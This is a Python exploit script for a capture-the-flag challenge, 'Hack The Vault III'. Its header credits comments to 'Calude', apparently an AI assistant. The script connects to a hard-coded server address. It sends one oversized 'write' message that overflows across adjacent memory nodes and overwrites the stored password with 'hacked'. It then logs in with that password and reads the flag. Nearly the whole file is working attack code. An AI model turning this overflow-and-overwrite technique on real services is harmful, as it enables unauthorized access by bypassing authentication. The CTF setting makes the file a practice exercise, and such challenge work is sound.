#!/usr/bin/env python3
"""
Hack The Vault III - exploit
Overflows through node1 -> node2 -> node3(password) via a single
oversized 'write' message, replacing the stored password with
a known value, then authenticates and reads the flag.

Usage: python3 solve_hack3.py [host] [port]

Calude writeup/comments
"""
import socket
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "34.40.133.67"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 6002

NEW_PASSWORD = b"hacked"

def build_payload():
    p  = b"A" * 32          # fills node1's 32-byte data area
    p += b" " * 8            # node2.tag      (non-NUL filler)
    p += b" " * 8            # node2.flag+pad (non-NUL filler)
    p += b" " * 8            # node2.next     (non-NUL filler)
    p += b"B" * 64           # fills node2's 64-byte data area
    p += b" " * 8            # node3.tag      (non-NUL filler)
    p += b" " * 8            # node3.flag+pad (non-NUL filler)
    p += b" " * 8            # node3.next     (non-NUL filler)
    p += NEW_PASSWORD        # overwrite the password bytes
    p += b"\x00"             # NUL terminator so strlen() stops here
    assert len(p) == 32+8+8+8+64+8+8+8+len(NEW_PASSWORD)+1
    return p

def recvuntil(s, marker, timeout=5):
    s.settimeout(timeout)
    data = b""
    try:
        while marker not in data:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

def main():
    s = socket.create_connection((HOST, PORT), timeout=10)
    print(recvuntil(s, b"auth\n").decode(errors="replace"))

    # 1) send the overflowing write
    s.sendall(b"write\n")
    print(recvuntil(s, b": ").decode(errors="replace"))
    s.sendall(build_payload() + b"\n")
    print(recvuntil(s, b"\n").decode(errors="replace"))  # "Your message ID is N."

    # 2) authenticate with the password we just planted
    s.sendall(b"auth\n")
    print(recvuntil(s, b": ").decode(errors="replace"))
    s.sendall(NEW_PASSWORD + b"\n")

    time.sleep(0.5)
    remainder = recvuntil(s, b"\x00", timeout=5)
    print(remainder.decode(errors="replace"))
    s.close()

if __name__ == "__main__":
    main()